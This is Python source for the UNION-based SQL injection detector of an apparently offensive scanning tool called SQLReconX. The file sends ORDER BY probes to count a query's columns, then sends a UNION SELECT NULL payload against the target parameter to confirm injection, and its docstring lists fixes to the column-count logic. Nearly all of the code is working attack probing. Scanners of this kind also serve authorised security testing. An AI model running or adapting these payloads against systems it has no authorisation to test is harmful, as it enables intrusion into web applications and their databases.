"""
SQLReconX v4.1 — UNION-Based Detector

FIX: col_count fallback to 2 is unsafe. The extractor was silently using
col_count=2 even when UNION detection didn't find a real column count.
This causes malformed extraction queries on targets with 1 or 3+ columns.

FIX: requests_made not tracked.

IMPROVEMENT: Proper NULL probe discovery across multiple column counts.
IMPROVEMENT: Returns col_count=0 explicitly when unknown (do NOT default to 2).
"""
from structlog import get_logger
from sqlreconx.core.models import DetectionResult
from sqlreconx.analysis.error_fingerprint import ErrorFingerprintDB

logger = get_logger(__name__)

MAX_COLS = 12


class UnionDetector:
    name = "union"

    def __init__(self, client, config, waf_info=None):
        self.client = client
        self.config = config
        self.fingerprint = ErrorFingerprintDB()
        self._requests = 0

    async def run(self, parsed, param, baseline) -> DetectionResult:
        if not baseline.stable:
            return DetectionResult(
                detector=self.name, status="unstable_target",
                confidence=0.0, requests_made=0,
            )

        self._requests = 0

        # Step 1: Discover column count with ORDER BY
        col_count = await self._probe_column_count(parsed, param, baseline)

        if col_count == 0:
            # Could not determine column count — do NOT guess
            return DetectionResult(
                detector=self.name, status="not_interesting",
                confidence=0.0, requests_made=self._requests,
                evidence={"column_count": 0, "reason": "could_not_determine_column_count"},
            )

        # Step 2: Confirm UNION SELECT with proper NULL columns
        nulls = ",".join(["NULL"] * col_count)
        union_payload = f"' UNION SELECT {nulls}-- -"

        try:
            resp = await self.client.request(
                parsed.method,
                parsed.build_url(param, union_payload),
                headers=parsed.headers,
                content=parsed.body,
            )
            self._requests += 1

            len_diff = abs(len(resp.text) - len(baseline.normalized_body))
            err = self.fingerprint.match(resp.text)

            # Success: response changed meaningfully without a SQL error
            if resp.status_code == baseline.status and len_diff > 10 and not err:
                logger.info("union_hit", param=param, columns=col_count,
                             len_diff=len_diff)
                return DetectionResult(
                    detector=self.name,
                    status="interesting",
                    confidence=0.78,
                    payload_used=union_payload,
                    evidence={
                        "column_count": col_count,         # EXACT count, never 0
                        "response_length_delta": len_diff,
                        "union_payload": union_payload,
                        "baseline_status": baseline.status,
                    },
                    requests_made=self._requests,
                )

            # Alternate: if we get an error on the UNION but had good ORDER BY
            # it means the types are incompatible — still report col_count
            if err and col_count > 0:
                return DetectionResult(
                    detector=self.name,
                    status="not_interesting",
                    confidence=0.0,
                    requests_made=self._requests,
                    evidence={
                        "column_count": col_count,
                        "union_blocked_by": "type_mismatch_or_waf",
                    },
                )

        except Exception as e:
            self._requests += 1
            logger.warning("union_confirm_failed", error=str(e))

        return DetectionResult(
            detector=self.name, status="not_interesting",
            confidence=0.0, requests_made=self._requests,
        )

    async def _probe_column_count(self, parsed, param, baseline) -> int:
        """
        Use ORDER BY 1, 2, 3... to determine column count.
        Returns the number of columns confirmed, or 0 if cannot determine.
        """
        last_good = 0
        for col in range(1, MAX_COLS + 1):
            try:
                resp = await self.client.request(
                    parsed.method,
                    parsed.build_url(param, f"' ORDER BY {col}-- -"),
                    headers=parsed.headers,
                    content=parsed.body,
                )
                self._requests += 1

                err = self.fingerprint.match(resp.text)
                status_changed = resp.status_code != baseline.status

                if err or status_changed:
                    # Error at `col` means `col-1` was valid
                    # If last_good is 0, we couldn't confirm any columns
                    return last_good
                last_good = col
            except Exception:
                self._requests += 1
                # Network error — return what we have
                return last_good

        return last_good
